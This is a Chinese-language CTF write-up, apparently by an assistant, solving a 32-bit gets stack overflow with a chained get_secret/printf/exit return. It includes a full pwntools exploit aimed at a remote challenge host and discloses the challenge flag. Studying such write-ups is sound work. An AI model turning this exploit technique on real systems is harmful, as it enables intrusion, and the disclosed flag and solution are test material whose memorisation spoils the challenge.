恭喜通关，flag：**CTF2{3b8951bb-ff62-42b6-9380-6c0e1b505abc}**。下面把这题从“拿到文件”到“出 flag”完整复盘一遍，每个步骤都解释在做什么、为什么。

## 一、题目信息

| 项目 | 值 | 含义 |
|---|---|---|
| 架构 | i386（32 位） | 地址用 `p32` 打包，函数参数走栈（cdecl） |
| 链接方式 | **静态链接** | libc 编进了程序本体，没有 PLT/GOT 可用，但 `printf`/`exit` 等函数地址固定、直接在符号表里 |
| PIE | No PIE（基址 `0x8048000`） | 所有函数、变量地址固定不变，IDA 里看到的地址可直接用 |
| Canary | No canary found | 覆盖返回地址时没有任何校验拦你 |
| NX | NX enabled | 栈上的数据不能当代码执行，所以不能打 shellcode——但本题只是“跳去已有函数”，不受影响 |
| Stripped | No | 符号表完整，`elf.symbols[...]` 能自动解析函数名和全局变量名 |

漏洞逻辑一句话：`main` 用 `gets` 往 45 字节的栈缓冲区里不限长度地读输入 → 可以一路覆盖到返回地址，劫持程序流程。

## 二、分析思路是怎么一步步定的

**1. 看 `main`，找漏洞点**

```c
_BYTE v4[45];                 // 栈上 45 字节缓冲区
_printf("b0r4 v3r ...");
IO_gets(v4);                  // gets 不检查长度 = 栈溢出
```

`gets` 读到换行为止，想写多少写多少。栈上从 buf 往上依次是：**缓冲区 → （可能有 saved ebp）→ 返回地址**。覆盖返回地址，`main` 执行 `return` 时就会跳到我们指定的任意地址。

**2. 找“win”——本题的后门函数**

`get_secret`：打开 `flag.txt`，`fgets` 读进全局变量 `fl4g`，然后关闭文件返回。**它什么都不打印**。所以只跳它，flag 读进内存后程序就崩了，你收不到任何东西。这决定了本题不是最简单的 ret2text。

**3. 定技术：让两个函数接力执行**

需要的效果是：

```
get_secret()          # 把 flag 读进 fl4g
printf(fl4g)          # 再把 fl4g 打印出来
exit()                # 正常退出，刷新输出缓冲区，保证 flag 真的发出来
```

32 位 cdecl 的规则帮了大忙：**函数从栈上取返回地址，参数就放在返回地址后面**。所以溢出时按顺序摆地址，就能让程序一个 ret 接一个 ret 地执行下去。

## 三、payload 的结构（本题核心）

最终 payload = 45 字节填充 + 4 个地址，共 61 字节：

```
[ 'A' × 45      ]   填满缓冲区，正好到达返回地址
[ get_secret    ]   ← main return 跳到这里；它 return 时取下一项作为去向
[ printf        ]   ← 作为 get_secret 的返回地址：get_secret 一结束就进入 printf
[ exit          ]   ← 作为 printf 的返回地址：打印完正常退出并 flush
[ fl4g 地址     ]   ← printf 的参数，等价于执行 printf(fl4g)
```

关键地址表（从符号表 / 你的 gdb 日志确认）：

| 名称 | 地址 | 作用 |
|---|---|---|
| `get_secret` | `0x080489a0` | 读 flag.txt 到全局变量 |
| `printf` | `0x0804f0a0` | 打印 flag（`puts` 被静态链接裁掉了，用 `main` 里必有的 `printf` 替代） |
| `exit` | `0x0804e660` | 正常退出、刷新输出缓冲区 |
| `fl4g` | `0x080eca2d` | 存放 flag 的全局变量（.bss 段） |

## 四、offset 为什么从 49 改成 45（本题最大的坑）

一开始按 IDA 注释 `[ebp-2Dh]` 推：buf 45 字节 + saved ebp 4 字节 = **offset 49**。结果远程、本地都 `dumped core`。

于是回本地用 gdb 复现，崩溃现场是：

```
eip = 0x41414141            ← ret 跳到了填充的 'AAAA'
esp 指向栈上:  get_secret → printf → exit → fl4g    ← 我们的地址链完好地排在后面
```

这两行合起来说明：程序取返回地址时，取到的是我们填充区的 A，而真正的地址链整体**晚了 4 字节**。也就是说返回地址就紧跟在 45 字节 buf 之后，**这个函数没有 saved ebp 项**，正确 offset = **45**。改完立刻本地出 `flag{local_test_ok}`。

记住这个排查套路：**`eip = 0x41414141` 而你的地址链完好地躺在栈上 = offset 多算了；IDA 的栈帧注释只是参考，实测结果优先。**

## 五、本地验证再上手远程（标准节奏）

1. WSL 里 `echo 'flag{local_test_ok}' > flag.txt`，造一个假 flag；
2. 生成 payload 文件，本地喂给程序：`./pwn < payload.bin`，看到假 flag = 链完全正确；
3. 切回 `remote(...)` 打远程，输出真 flag。

另外本题提示语 `printf` 没带 `\n`，远程输出是全缓冲，提示语可能根本发不出来——所以 exp 里**不用 `recvuntil` 等提示语，直接 `sendline` 再 `recvall`**，避免死等。

## 六、最终 exp

```python
from pwn import *

context.arch = 'i386'
context.log_level = 'debug'

elf = ELF('./d5288a1ad6a1d3fb49a4612cdfb0d8ee8cfc2c54bfe0d7a4589806425742638d')

get_secret = elf.symbols['get_secret']  # 0x080489a0
fl4g       = elf.symbols['fl4g']        # 0x080eca2d
print_addr = elf.symbols['printf']      # 0x0804f0a0
exit_addr  = elf.symbols['exit']        # 0x0804e660

host = 'kfhjipzmbof72lnbohyzcqww3m.env.ctf2.wetolink.com'
r = remote(host, 9997, ssl=True, sni=host)

payload  = b'A' * 45
payload += p32(get_secret) + p32(print_addr) + p32(exit_addr) + p32(fl4g)

r.sendline(payload)
print(r.recvall(timeout=5).decode(errors='ignore'))
```

## 七、这题带走的知识点

1. **gets 类栈溢出**：写穿缓冲区 → 覆盖返回地址 → 控制程序跳去哪。
2. **win 不一定直接给 flag**：只读进全局变量的 win，需要再串一个打印函数。
3. **32 位 cdecl 链式调用**：`[函数A][函数B][B的返回地址][B的参数]`，A return 进 B，参数跟在 B 的返回地址后面。
4. **静态链接的特点**：没有 PLT/GOT，但 libc 函数本体在程序里、地址固定；没被用到的函数（如 `puts`）会被裁掉，用符号表里实际存在的（如 `printf`）。
5. **`exit` 收尾的意义**：远程全缓冲下，直接崩溃会丢掉缓冲里的输出，`exit` 正常退出会 flush，flag 不丢。
6. **offset 实测法**：本地 gdb 复现，`eip = 0x41414141` + 栈内容对照，一眼看出差几字节；不要拿错误 offset 在远程反复盲试。
7. **通用流程**：看保护 → 看逻辑找漏洞和 win → 定技术 → 算 offset → 本地假 flag 验证 → 远程收 flag。

下一题可以挑战“win 需要校验参数”的类型（在链里多摆两个参数）或 64 位 ret2text（参数改走 `rdi` 寄存器，需要 `pop rdi; ret` gadget），套路都是这次这套的延伸。